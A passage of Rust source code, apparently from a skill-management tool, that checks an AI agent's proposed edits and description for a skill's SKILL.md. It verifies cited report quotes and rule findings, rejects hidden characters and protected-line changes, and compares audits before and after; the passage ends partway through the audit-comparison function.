//! The check of an agent's reply to «اقترح تحسينًا» (SPEC 0.9; proposal
//! §3.1, §3.2 and §3.5). Nothing here calls a model or writes to the vault,
//! Git or local state: it reads the skill, its metadata and the saved
//! skill-health reports, and builds two private copies of the skill (before
//! and after) under the local state directory for the C18 rules, removed
//! when the check ends.
//!
//! «The current text» is SKILL.md as dist is built from it, in memory: the
//! source with its active description and its approved rounds
//! ([`crate::build::described_source_payload`]). Every replacement of the
//! reply is applied to that body, every rule is computed on it, and the
//! audit runs on that payload before and after, as A2 does for activation.
//!
//! The reply is agent output: data, never instructions. Nothing in it
//! decides anything by its meaning (proposal §2): evidence is checked
//! structurally, and the user judges whether an edit answers its evidence.
use super::{Edit, EditFailure, MAX_CHANGED_LINES, MAX_EDITS, MAX_NEW_CHARS, diff};
use crate::agent_load::{self, AgentLoad};
use crate::build::{ActivationPayload, PayloadEntry};
use crate::description_support::{self as support, SentenceSupport};
use crate::skill_health::{self, HealthReport};
use crate::vault::Vault;
use crate::{Audit, AuditFinding, Error, Result, index};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};

/// A replacement or the description breaks a rule of §3.1 (proposal §3.10;
/// recommendation of the implementer, waiting for the owner).
pub const EDIT_INVALID: &str = "IMPROVEMENT_EDIT_INVALID";
/// A hidden or control character in `new`, the description or a quote
/// (§3.1), the code KIN-27 gives it.
pub const INVALID_TEXT: &str = "DESCRIPTION_INVALID_TEXT";
/// The proposed description does not go into the frontmatter and read back
/// unchanged: the code the description approval gives it.
pub const DOES_NOT_FIT: &str = "DESCRIPTION_DOES_NOT_FIT";
/// The cited report is not saved for this skill within the retention.
pub const EVIDENCE_REPORT_NOT_FOUND: &str = "EVIDENCE_REPORT_NOT_FOUND";
/// The cited field of the report was withheld (A1).
pub const EVIDENCE_FIELD_WITHHELD: &str = "EVIDENCE_FIELD_WITHHELD";
/// The quote is not one whole sentence of the cited field.
pub const EVIDENCE_QUOTE_NOT_WHOLE_SENTENCE: &str = "EVIDENCE_QUOTE_NOT_WHOLE_SENTENCE";
/// The quote is shorter than KIN-27's minimum.
pub const EVIDENCE_QUOTE_TOO_SHORT: &str = "EVIDENCE_QUOTE_TOO_SHORT";
/// The cited C18 or style rule does not fire on the current text.
pub const EVIDENCE_RULE_NOT_FIRING: &str = "EVIDENCE_RULE_NOT_FIRING";
/// A replacement or the description came without evidence.
pub const EVIDENCE_MISSING: &str = "EVIDENCE_MISSING";

/// Evidence items checked for one replacement or the description; any
/// after them are ignored, as KIN-27 ignores claims after
/// [`support::CLAIMS_PER_SENTENCE`] (proposal §3.2).
pub const EVIDENCE_PER_CHANGE: usize = 5;
/// The largest SKILL.md, before or after (proposal §3.1 and §3.3).
pub const SKILL_MD_LIMIT: usize = 1024 * 1024;
/// The longest description, as everywhere in Kinana.
pub const DESCRIPTION_LIMIT: usize = 1024;
/// The fields of a report a quote may come from.
pub const REPORT_FIELDS: [&str; 4] = ["tried", "expected", "happened", "fix"];

/// One piece of evidence, as the agent returned it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case", deny_unknown_fields)]
pub enum Evidence {
    /// A whole sentence of one field of a saved report (level 1).
    Report {
        report_id: String,
        field: String,
        quote: String,
    },
    /// A C18 or style rule (`CL-2`, `ST-2`, ...) that fires now.
    Rule { rule: String },
}

impl Evidence {
    /// How a verified piece is stored in `[[improvement.rounds]]`:
    /// `report:<id>` or `rule:<RULE-ID>`.
    pub fn key(&self) -> String {
        match self {
            Self::Report { report_id, .. } => format!("report:{report_id}"),
            Self::Rule { rule } => format!("rule:{rule}"),
        }
    }
}

/// One replacement, as the agent returned it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ProposedEdit {
    pub old: String,
    pub new: String,
    pub evidence: Vec<Evidence>,
}

impl ProposedEdit {
    pub fn edit(&self) -> Edit {
        Edit {
            old: self.old.clone(),
            new: self.new.clone(),
        }
    }
}

/// A new description, as the agent returned it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ProposedDescription {
    pub new: String,
    pub evidence: Vec<Evidence>,
}

/// The agent's whole reply (proposal §3.3), after the strict schema.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Reply {
    pub edits: Vec<ProposedEdit>,
    pub description: Option<ProposedDescription>,
    /// At most [`super::propose::SUMMARY_LIMIT`] characters, shown as raw
    /// text.
    pub summary: String,
}

impl Reply {
    /// The replacements alone, as they would be stored in a round.
    pub fn edits(&self) -> Vec<Edit> {
        self.edits.iter().map(ProposedEdit::edit).collect()
    }
}

/// What a problem or a piece of evidence belongs to.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case", deny_unknown_fields)]
pub enum Target {
    /// The replacement at `index` (0-based) of `edits`.
    Edit {
        index: usize,
    },
    Description,
    /// The reply as a whole.
    Reply,
}

/// Why a proposal cannot be approved, apart from its evidence.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Problem {
    pub target: Target,
    /// [`EDIT_INVALID`], [`INVALID_TEXT`], [`DOES_NOT_FIT`] or
    /// [`super::protected::PROTECTED_LINE`].
    pub code: String,
    /// A fixed word: `empty`, `not_found`, `not_unique`, `unchanged`,
    /// `overlaps`, `touches_frontmatter`, `too_many_edits`, `new_too_long`,
    /// `too_many_changed_lines`, `too_large`, `unreadable`, `name_changed`,
    /// `description_too_long`, `nothing_proposed`, `hidden_characters`,
    /// `hidden_characters_in_quote`; with `IMPROVEMENT_PROTECTED_LINE`,
    /// `forbidden_character`, `code_line`, `nfkc_word` or `new_word`.
    pub reason: String,
}

/// The report a verified (or failed) report evidence names, as shown next
/// to it; never sent to a model.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ReportShown {
    pub agent: String,
    pub project: PathBuf,
    pub received_at: String,
    pub outcome: String,
}

/// One piece of evidence and what the check found.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct EvidenceCheck {
    pub target: Target,
    /// `None` for [`EVIDENCE_MISSING`].
    pub evidence: Option<Evidence>,
    pub verified: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason_code: Option<String>,
    /// The quote after whitespace normalization, for a report.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub quote: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub report: Option<ReportShown>,
    /// The rule's finding on the current text (source and date for a docs
    /// or spec rule), when it fires.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub rule: Option<agent_load::Finding>,
}

/// The audit before and after, and whether it got worse (proposal §3.5):
/// the level rose, a finding is new (rule, file and its whole line in the
/// payload after whitespace normalization, not the excerpt shown; line
/// numbers are not compared, so moved lines are the same finding), or one
/// became strong.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct AuditComparison {
    pub before: Audit,
    pub after: Audit,
    pub worse: bool,
    pub level_raised: bool,
    /// The findings after the edit that are new or stronger: for each such
    /// finding (rule, file and whole line), the ones past the count before,
    /// at most [`WORSE_SHOWN`].
    pub worse_findings: Vec<AuditFinding>,
    /// Worse findings left out of `worse_findings` past [`WORSE_SHOWN`], or
    /// because the comparison reached its limit; never silently cut.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub worse_omitted: usize,
}

fn is_zero(value: &usize) -> bool {
    *value == 0
}

/// The most worse findings a comparison names.
pub const WORSE_SHOWN: usize = 200;

/// The proposed description beside the active one: KIN-27's results for
/// display only (proposal §3.5, item 5).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct DescriptionCheck {
    pub active: String,
    pub new: String,
    /// Every sentence of `new` that is not word for word in `active`, with
    /// the result of a quote from the skill (none is asked for here, so
    /// `QUOTE_MISSING`) and its hints.
    pub sentences: Vec<Sentence>,
    /// Every sentence of `active` that `new` leaves out
    /// (`ORIGINAL_SENTENCE_DROPPED`).
    pub dropped: Vec<Sentence>,
}

/// One sentence of KIN-27's check as the preview shows it: the fields of
/// [`SentenceSupport`], which is not read back, so a saved proposal can be.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Sentence {
    pub sentence: String,
    pub supported: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason_code: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub hints: Vec<String>,
}

impl From<SentenceSupport> for Sentence {
    fn from(support: SentenceSupport) -> Self {
        Self {
            sentence: support.sentence,
            supported: support.supported,
            reason_code: support.reason_code,
            hints: support.hints,
        }
    }
}

/// The state a check was made on (proposal §3.4 and §3.8).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct State {
    /// blake3 of `meta/<id>.toml`, `blake3:<hex>`.
    pub meta: String,
    /// `content_hash` of `skills/<id>/`.
    pub content_hash: String,
    /// blake3 of the current SKILL.md as built, `blake3:<hex>`.
    pub skill_md: String,
    /// blake3 of the active description, `blake3:<hex>`.
    pub description: String,
}

/// Everything the preview shows about one reply (proposal §3.5 and §3.6).
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Checked {
    pub id: String,
    pub reply: Reply,
    /// No problem, every piece of evidence verified, and something to
    /// change (س2: أ). A worse audit does not change it: it needs its own
    /// confirmation at approval (proposal §3.7).
    pub approvable: bool,
    pub problems: Vec<Problem>,
    pub evidence: Vec<EvidenceCheck>,
    /// Evidence after the first [`EVIDENCE_PER_CHANGE`] of a change.
    pub ignored_evidence: usize,
    /// The unified diff of SKILL.md, current to proposed. `None` when the
    /// replacements cannot be applied, or past [`diff::MAX_DIFFERENCES`].
    pub diff: Option<String>,
    /// Lines added plus removed in the body; `None` as for `diff`.
    pub changed_lines: Option<usize>,
    /// blake3 of SKILL.md after the proposal, `blake3:<hex>`.
    pub after: Option<String>,
    /// SKILL.md after the proposal, as dist would be built: the text the
    /// diff leads to, byte for byte (`i4`).
    pub proposed: Option<String>,
    pub audit: Option<AuditComparison>,
    pub agent_load_before: Vec<AgentLoad>,
    pub agent_load_after: Option<Vec<AgentLoad>>,
    pub description: Option<DescriptionCheck>,
    pub state: State,
    pub checked_at: String,
}

/// The skill as the check reads it.
pub(crate) struct Current {
    pub(crate) payload: ActivationPayload,
    /// SKILL.md as built.
    pub(crate) text: String,
    pub(crate) state: State,
    pub(crate) name: String,
    pub(crate) description: String,
    pub(crate) meta: crate::SkillMetadata,
}

pub(crate) fn digest(bytes: &[u8]) -> String {
    format!("blake3:{}", blake3::hash(bytes).to_hex())
}

fn skill_md(payload: &ActivationPayload) -> Option<&[u8]> {
    payload
        .entries
        .iter()
        .find(|entry| entry.relative == Path::new("SKILL.md"))
        .and_then(|entry| entry.bytes.as_deref())
}

fn unreadable(id: &str) -> Error {
    Error::new(
        "SKILL_MD_UNREADABLE",
        format!(
            "SKILL.md of {} is not UTF-8 text of at most 1 MiB with a frontmatter",
            crate::names::visible(id)
        ),
    )
}

/// The skill now: its metadata, its payload as dist is built from it, and
/// the fingerprints of both.
pub(crate) fn current(vault: &Vault, id: &str) -> Result<Current> {
    let (meta, bytes) = crate::edit::read_snapshot(vault, id)?;
    let skill = index::validate_path(&vault.root.join("skills").join(id))?;
    let payload = crate::build::described_source_payload(&skill, &meta)?;
    let text = skill_md(&payload)
        .filter(|bytes| bytes.len() <= SKILL_MD_LIMIT)
        .and_then(|bytes| std::str::from_utf8(bytes).ok())
        .ok_or_else(|| unreadable(id))?
        .to_owned();
    let manifest = crate::frontmatter::parse_skill(&text)?;
    if super::split(&text).is_none() {
        return Err(unreadable(id));
    }
    let state = State {
        meta: digest(&bytes),
        content_hash: meta.content_hash.clone(),
        skill_md: digest(text.as_bytes()),
        description: digest(manifest.description.as_bytes()),
    };
    Ok(Current {
        payload,
        text,
        state,
        name: manifest.name,
        description: manifest.description,
        meta,
    })
}

/// The state of `id` now, for comparing with a saved check (§3.8).
pub fn current_state(vault: &Vault, id: &str) -> Result<State> {
    Ok(current(vault, id)?.state)
}

/// A private directory under the local state directory, removed on drop.
pub(crate) struct Scratch(PathBuf);

impl Scratch {
    pub(crate) fn create(vault: &Vault) -> Result<Self> {
        use std::sync::atomic::{AtomicU64, Ordering};
        static NEXT: AtomicU64 = AtomicU64::new(0);
        let parent = vault
            .index_path
            .parent()
            .ok_or_else(|| Error::new("INVALID_PATH", "Index path has no parent"))?;
        let root = index::validate_path(&parent.join("tmp"))?;
        fs::create_dir_all(&root)?;
        for _ in 0..16 {
            let nanos = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map_or(0, |elapsed| elapsed.as_nanos());
            let path = root.join(format!(
                "improve-{:x}-{:x}-{:x}",
                crate::scratch::process_tag(),
                crate::scratch::clock_tag(nanos),
                NEXT.fetch_add(1, Ordering::Relaxed)
            ));
            let mut builder = fs::DirBuilder::new();
            #[cfg(unix)]
            {
                use std::os::unix::fs::DirBuilderExt;
                builder.mode(0o700);
            }
            match builder.create(&path) {
                Ok(()) => return Ok(Self(path)),
                Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => continue,
                Err(error) => return Err(error.into()),
            }
        }
        Err(Error::new(
            "TEMP_CONFLICT",
            "Could not allocate a private temporary directory",
        ))
    }

    /// `entries` written as `<this>/<name>/<id>/`: private files and
    /// folders, so the folder's name is the skill's, as in the vault.
    pub(crate) fn write(&self, name: &str, id: &str, entries: &[PayloadEntry]) -> Result<PathBuf> {
        let skill = self.0.join(name).join(id);
        private_directory(&self.0.join(name))?;
        private_directory(&skill)?;
        for entry in entries {
            let path = index::validate_path(&skill.join(&entry.relative))?;
            match &entry.bytes {
                None => private_directory(&path)?,
                Some(bytes) => {
                    let mut options = fs::OpenOptions::new();
                    options.write(true).create_new(true);
                    #[cfg(unix)]
                    {
                        use std::os::unix::fs::OpenOptionsExt;
                        options.mode(0o600);
                    }
                    std::io::Write::write_all(&mut options.open(&path)?, bytes)?;
                }
            }
        }
        Ok(skill)
    }
}

fn private_directory(path: &Path) -> Result<()> {
    let mut builder = fs::DirBuilder::new();
    #[cfg(unix)]
    {
        use std::os::unix::fs::DirBuilderExt;
        builder.mode(0o700);
    }
    builder.create(path)?;
    Ok(())
}

impl Drop for Scratch {
    fn drop(&mut self) {
        let _cleanup = fs::remove_dir_all(&self.0);
    }
}

/// The C18 and style rules on `entries` (a skill's payload), on a private
/// copy named `id`.
pub(crate) fn rules_on(
    scratch: &Scratch,
    name: &str,
    id: &str,
    entries: &[PayloadEntry],
) -> Result<Vec<AgentLoad>> {
    agent_load::check(&scratch.write(name, id, entries)?)
}

/// Every rule that fires in `rows`, each once, with its finding.
pub(crate) fn fired(rows: &[AgentLoad]) -> BTreeMap<String, agent_load::Finding> {
    let mut fired = BTreeMap::new();
    for row in rows {
        for finding in &row.findings {
            fired
                .entry(finding.rule.id().to_owned())
                .or_insert_with(|| finding.clone());
        }
    }
    fired
}

/// Whether `text` holds a control character other than a line break, tab
/// or carriage return, or a hidden or reordering character
/// ([`support::has_direction_control`]): a quote or a rule id. New text for
/// the body is judged by [`super::hidden_in_body`], which also refuses a
/// carriage return alone.
pub(crate) fn hidden_in_text(text: &str) -> bool {
    text.chars()
        .any(|c| c.is_control() && !matches!(c, '\n' | '\t' | '\r'))
        || support::has_direction_control(text)
}

/// The description rule of KIN-27: any control or hidden character.
fn hidden_in_description(text: &str) -> bool {
    text.chars().any(char::is_control) || support::has_direction_control(text)
}

fn problem(target: Target, code: &str, reason: &str) -> Problem {
    Problem {
        target,
        code: code.into(),
        reason: reason.into(),
    }
}

fn failure_reason(reason: EditFailure) -> &'static str {
    match reason {
        EditFailure::Empty => "empty",
        EditFailure::NotFound => "not_found",
        EditFailure::NotUnique => "not_unique",
        EditFailure::Unchanged => "unchanged",
        EditFailure::Overlaps => "overlaps",
        EditFailure::ProtectedLine => "protected_line",
    }
}

/// Checks `reply` for `id` against the skill as it is now.
pub fn check(vault: &Vault, id: &str, reply: &Reply) -> Result<Checked> {
    check_at(vault, id, reply, skill_health::now()?)
}

/// [`check`] at a given time (seconds since the epoch): the reports' age.
pub fn check_at(vault: &Vault, id: &str, reply: &Reply, now: u64) -> Result<Checked> {
    let current = current(vault, id)?;
    let scratch = Scratch::create(vault)?;
    let before_rules = rules_on(&scratch, "before", id, &current.payload.entries)?;
    let checked_at = skill_health::format_utc(now);
    let (front, body) = super::split(&current.text).ok_or_else(|| unreadable(id))?;
    let mut problems = Vec::new();
    // The files of the skill as the build reads them (0.10 item 2).
    let files = super::protected::files_of(&current.payload.entries);

    // §3.1: the replacements.
    if reply.edits.len() > MAX_EDITS {
        problems.push(problem(Target::Reply, EDIT_INVALID, "too_many_edits"));
    }
    for (index, edit) in reply.edits.iter().enumerate() {
        let target = Target::Edit { index };
        if edit.new.chars().count() > MAX_NEW_CHARS {
            problems.push(problem(target, EDIT_INVALID, "new_too_long"));
        }
        if super::hidden_in_body(&edit.new) {
            problems.push(problem(target, INVALID_TEXT, "hidden_characters"));
        }
        if !edit.old.is_empty() && !body.contains(&edit.old) && front.contains(&edit.old) {
            problems.push(problem(target, EDIT_INVALID, "touches_frontmatter"));
        }
    }
    let edits = reply.edits();
    let new_body = match super::apply_edits(body, &edits) {
        Ok(text) => {
            if let Some(index) = super::lone_carriage_return_at_seam(body, &edits) {
                let target = Target::Edit { index };
                if !problems
                    .iter()
                    .any(|p| p.target == target && p.reason == "hidden_characters")
                {
                    problems.push(problem(target, INVALID_TEXT, "hidden_characters"));
                }
            }
            // The allow list: refused outright, no box (owner, 2026-12-06,
            // second S3 decision).
            for (index, kind) in
                super::protected::changes_in(&current.text, body, &edits, &text, &files)
            {
                problems.push(problem(
                    Target::Edit { index },
                    super::protected::PROTECTED_LINE,
                    kind.reason(),
                ));
            }
            Some(text)
        }
        Err(error) => {
            let target = Target::Edit { index: error.index };
            // Already named as touching the frontmatter.
            if !problems
                .iter()
                .any(|p| p.target == target && p.reason == "touches_frontmatter")
            {
                problems.push(problem(target, EDIT_INVALID, failure_reason(error.reason)));
            }
            None
        }
    };

    // §3.1: the description.
    let mut description_check = None;
    let mut description_ok = true;
    if let Some(proposed) = &reply.description {
        let new = &proposed.new;
        let target = Target::Description;
        let before = problems.len();
        if new.trim().is_empty() || hidden_in_description(new) {
            problems.push(problem(target, INVALID_TEXT, "hidden_characters"));
        } else if new.chars().count() > DESCRIPTION_LIMIT {
            problems.push(problem(target, EDIT_INVALID, "description_too_long"));
        } else if crate::review::same_description(new, &current.description) {
            problems.push(problem(target, EDIT_INVALID, "unchanged"));
        } else if !crate::build::description_fits(&current.text, new) {
            problems.push(problem(target, DOES_NOT_FIT, "does_not_fit"));
        } else if let Some(kind) = super::protected::description_change_in(
            &current.text,
            &current.description,
            new,
            &files,
        ) {
            problems.push(problem(
                target,
                super::protected::PROTECTED_LINE,
                kind.reason(),
            ));
        }
        description_ok = problems.len() == before;
        let stub = crate::ClassificationProposal {
            category: String::new(),
            stack: Vec::new(),
            stage: Vec::new(),
            tags: Vec::new(),
            role: String::new(),
            when_to_use: String::new(),
            when_not: String::new(),
            improved_description: new.clone(),
            overlaps_with: Vec::new(),
            confidence: 0.0,
            category_reason: String::new(),
            description_support: Vec::new(),
        };
        let skill = index::validate_path(&vault.root.join("skills").join(id))?;
        description_check = Some(DescriptionCheck {
            active: current.description.clone(),
            new: new.clone(),
            sentences: support::check(&skill, &current.description, &stub)
                .into_iter()
                .map(Sentence::from)
                .collect(),
            dropped: support::dropped(&current.description, new)
                .into_iter()
                .map(Sentence::from)
                .collect(),
        });
    }
    if reply.edits.is_empty() && reply.description.is_none() {
        problems.push(problem(Target::Reply, EDIT_INVALID, "nothing_proposed"));
    }

    // The text after, when the replacements and the description apply.
    let mut after_text = None;
    if let (Some(new_body), true) = (&new_body, description_ok) {
        let described = match &reply.description {
            None => Some(current.text.clone()),
            Some(proposed) => described_with(vault, id, &current.meta, &proposed.new)?,
        };
        let joined =
            described
                .as_deref()
                .and_then(super::split)
                .and_then(|(new_front, described_body)| {
                    (described_body == body).then(|| format!("{new_front}{new_body}"))
                });
        match joined {
            None => problems.push(problem(Target::Reply, EDIT_INVALID, "unreadable")),
            Some(text) if text.len() > SKILL_MD_LIMIT => {
                problems.push(problem(Target::Reply, EDIT_INVALID, "too_large"));
            }
            Some(text) => match crate::frontmatter::parse_skill(&text) {
                Err(_) => problems.push(problem(Target::Reply, EDIT_INVALID, "unreadable")),
                Ok(manifest) if manifest.name != current.name => {
                    problems.push(problem(Target::Reply, EDIT_INVALID, "name_changed"));
                }
                Ok(_) => after_text = Some(text),
            },
        }
    }
    let changed_lines = new_body
        .as_deref()
        .and_then(|new_body| diff::changed_lines(body, new_body));
    if new_body.is_some() && changed_lines.is_none_or(|lines| lines > MAX_CHANGED_LINES) {
        problems.push(problem(
            Target::Reply,
            EDIT_INVALID,
            "too_many_changed_lines",
        ));
    }
    let diff = after_text
        .as_deref()
        .and_then(|after| diff::unified(&current.text, after, "SKILL.md"));

    // §3.5: the audit and the rules after.
    let (audit, agent_load_after) = match &after_text {
        Some(after) => {
            let mut entries = current.payload.entries.clone();
            for entry in &mut entries {
                if entry.relative == Path::new("SKILL.md") {
                    entry.bytes = Some(after.as_bytes().to_vec());
                }
            }
            let comparison = compare(&current.payload.entries, &entries);
            let rules = rules_on(&scratch, "after", id, &entries)?;
            (Some(comparison), Some(rules))
        }
        None => (None, None),
    };

    // §3.2: the evidence.
    let fired_now = fired(&before_rules);
    let mut reports: Option<Vec<HealthReport>> = None;
    let mut evidence = Vec::new();
    let mut ignored_evidence = 0;
    let changes = reply
        .edits
        .iter()
        .enumerate()
        .map(|(index, edit)| (Target::Edit { index }, &edit.evidence))
        .chain(
            reply
                .description
                .iter()
                .map(|description| (Target::Description, &description.evidence)),
        );
    for (target, items) in changes {
        if items.is_empty() {
            evidence.push(EvidenceCheck {
                target,
                evidence: None,
                verified: false,
                reason_code: Some(EVIDENCE_MISSING.into()),
                quote: None,
                report: None,
                rule: None,
            });
            continue;
        }
        ignored_evidence += items.len().saturating_sub(EVIDENCE_PER_CHANGE);
        // A hidden character stops the proposal in any quote, checked or not.
        if items.iter().any(|item| match item {
            Evidence::Report { quote, .. } => hidden_in_text(quote),
            Evidence::Rule { rule } => hidden_in_text(rule),
        }) {
            problems.push(problem(target, INVALID_TEXT, "hidden_characters_in_quote"));
        }
        for item in items.iter().take(EVIDENCE_PER_CHANGE) {
            let result = match item {
                Evidence::Rule { rule } => {
                    let finding = fired_now.get(rule).cloned();
                    EvidenceCheck {
                        target,
                        evidence: Some(item.clone()),
                        verified: finding.is_some(),
                        reason_code: finding.is_none().then(|| EVIDENCE_RULE_NOT_FIRING.into()),
                        quote: None,
                        report: None,
                        rule: finding,
                    }
                }
                Evidence::Report {
                    report_id,
                    field,
                    quote,
                } => {
                    if reports.is_none() {
                        // Reports of registered projects only, as `health`
                        // shows them (S5): another one is not found. Tested
                        // by A1 again before a quote is verified against it
                        // (S4): a field that may reveal a secret is withheld.
                        // Its absolute paths are written as they were sent
                        // (L5), so a quote is verified against what the
                        // model saw.
                        let registered = skill_health::registered(vault)?;
                        reports = Some(
                            skill_health::reports_at(vault, now)?
                                .into_iter()
                                .filter(|report| registered.contains(&report.project))
                                .map(skill_health::for_model)
                                .collect(),
                        );
                    }
                    let saved = reports
                        .as_deref()
                        .unwrap_or_default()
                        .iter()
                        .find(|report| report.id == *report_id && report.skill_id == id);
                    report_evidence(target, item, saved, field, quote)
                }
            };
            evidence.push(result);
        }
    }

    let approvable =
        problems.is_empty() && after_text.is_some() && evidence.iter().all(|item| item.verified);
    Ok(Checked {
        id: id.to_owned(),
        reply: reply.clone(),
        approvable,
        problems,
        evidence,
        ignored_evidence,
        diff,
        changed_lines,
        after: after_text.as_deref().map(|text| digest(text.as_bytes())),
        proposed: after_text,
        audit,
        agent_load_before: before_rules,
        agent_load_after,
        description: description_check,
        state: current.state,
        checked_at,
    })
}

/// SKILL.md as dist would be built with `description` approved: the same
/// build step, on a copy of the metadata. `None` when it does not build.
fn described_with(
    vault: &Vault,
    id: &str,
    meta: &crate::SkillMetadata,
    description: &str,
) -> Result<Option<String>> {
    let mut meta = meta.clone();
    meta.description.improved = Some(description.to_owned());
    meta.description.active = "improved".into();
    meta.description.approved_at = Some("preview".into());
    let skill = index::validate_path(&vault.root.join("skills").join(id))?;
    Ok(crate::build::described_source_payload(&skill, &meta)
        .ok()
        .and_then(|payload| {
            skill_md(&payload).and_then(|bytes| String::from_utf8(bytes.to_vec()).ok())
        }))
}

fn report_evidence(
    target: Target,
    item: &Evidence,
    saved: Option<&HealthReport>,
    field: &str,
    quote: &str,
) -> EvidenceCheck {
    let normalized = support::normalized(quote);
    let mut result = EvidenceCheck {
        target,
        evidence: Some(item.clone()),
        verified: false,
        reason_code: None,
        quote: (!normalized.is_empty()).then(|| normalized.clone()),
        report: saved.map(|report| ReportShown {
            agent: report.agent.clone(),
            project: report.project.clone(),
            received_at: report.received_at.clone(),
            outcome: report.outcome.clone(),
        }),
        rule: None,
    };
    let fail = |mut result: EvidenceCheck, code: &str| {
        result.reason_code = Some(code.into());
        result
    };
    let Some(report) = saved else {
        return fail(result, EVIDENCE_REPORT_NOT_FOUND);
    };
    // `Err`: the field was withheld; `Ok("")`: there is no such text (an
    // unknown field, or a `fix` that was not sent).
    let withheld = report.withheld.iter().any(|name| name == field);
    let text: std::result::Result<&str, ()> = match field {
        "tried" => report.tried.as_deref().ok_or(()),
        "expected" => report.expected.as_deref().ok_or(()),
        "happened" => report.happened.as_deref().ok_or(()),
        "fix" => match &report.fix {
            None => Ok(""),
            Some(fix) => fix.as_deref().ok_or(()),
        },
        _ => Ok(""),
    };
    let text = match text {
        Ok(text) if !withheld => text,
        _ => return fail(result, EVIDENCE_FIELD_WITHHELD),
    };
    if normalized
        .split(' ')
        .filter(|word| !word.is_empty())
        .count()
        < support::QUOTE_MIN_WORDS
        || normalized.chars().count() < support::QUOTE_MIN_CHARACTERS
    {
        return fail(result, EVIDENCE_QUOTE_TOO_SHORT);
    }
    if !support::whole_sentences(text).contains(&normalized) {
        return fail(result, EVIDENCE_QUOTE_NOT_WHOLE_SENTENCE);
    }
    result.verified = true;
    result
}

fn level_rank(level: &str) -> u8 {
    match level {
        "risky" => 2,
        "review" => 1,
        _ => 0,
    }
}

/// A finding's identity for the comparison: rule, file and the whole line
/// (or lines) it is on in the payload, after whitespace normalization, as a
/// blake3 fingerprint; line numbers are not part of it, so a moved line is
/// the same finding (S1, security review of 0.9). The shown excerpt is not
/// used: A1 withholds it, and it is cut at 160 characters, so two different
/// lines could show the same. The fingerprint is never shown or stored.
/// A finding with no line (a whole file: a script, a symbolic link) is
/// named by its reason code.
type FindingKey = (String, PathBuf, String);

/// The keys of `findings`, in order, read from the texts of `entries`.
fn finding_keys(entries: &[PayloadEntry], findings: &[AuditFinding]) -> Vec<FindingKey> {
    // Each file's text once, as the audit reads it (lossy UTF-8, by line).
    let mut texts: BTreeMap<&Path, String> = BTreeMap::new();
    for finding in findings.iter().filter(|finding| finding.line.is_some()) {
        if !texts.contains_key(finding.path.as_path())
            && let Some(bytes) = entries
                .iter()
                .find(|entry| entry.relative == finding.path)
                .and_then(|entry| entry.bytes.as_deref())
        {
            texts.insert(
                finding.path.as_path(),
                String::from_utf8_lossy(bytes).into_owned(),
            );
        }
    }
    let lines: BTreeMap<&Path, Vec<&str>> = texts
        .iter()
        .map(|(path, text)| (*path, text.lines().collect()))
        .collect();
    findings
        .iter()
        .map(|finding| {
            let print = finding.line.and_then(|line| {
                let file = lines.get(finding.path.as_path())?;
                let start = line.checked_sub(1)?;
                let end = finding.end_line.unwrap_or(line).max(line).min(file.len());
                let text = file.get(start..end)?.join("\n");
                Some(format!(
                    "line:{}",
                    blake3::hash(support::normalized(&text).as_bytes()).to_hex()
                ))
            });
            (
                finding.rule.clone(),
                finding.path.clone(),
                print.unwrap_or_else(|| format!("<{}>", finding.reason_code)),
            )
        })
        .collect()
}

/// The audit comparison of §3.5, structural only: the audit of the payload
/// before and after the edit. The comparison reads every finding, past the
/// byte budget of the details (S2, security review of 0.9), so a new
/// finding counted only in «additional audit findings omitted» is new; the
/// audits shown are the usual ones, and the findings that got worse are
/// named even when they are past the budget of the audit shown.
pub(crate) fn compare(before: &[PayloadEntry], after: &[PayloadEntry]) -> AuditComparison {
    let ((before_full, _), (after_full, overflow)) = (
        crate::audit::audit_payload_complete(before),
        crate::audit::audit_payload_complete(after),
    );
    let mut comparison = compare_audits(before_full, before, after_full, after);
    if overflow {
        // Past the comparison's limit nothing proves the edit is not worse.
        comparison.worse = true;
        comparison.worse_omitted = comparison.worse_omitted.max(1);
    }
    comparison.before = crate::audit::audit_payload(before);
    comparison.after = crate::audit::audit_payload(after);
    comparison
}

fn compare_audits(
    before: Audit,
    before_entries: &[PayloadEntry],
    after: Audit,
    after_entries: &[PayloadEntry],
) -> AuditComparison {
    let count = |audit: &Audit, keys: &[FindingKey]| {
        let mut counts: BTreeMap<FindingKey, (usize, usize)> = BTreeMap::new();
        for (finding, key) in audit.details.iter().zip(keys) {
            let entry = counts.entry(key.clone()).or_default();
            entry.0 += 1;
            entry.1 += usize::from(finding.strength == "strong");
        }
        counts
    };
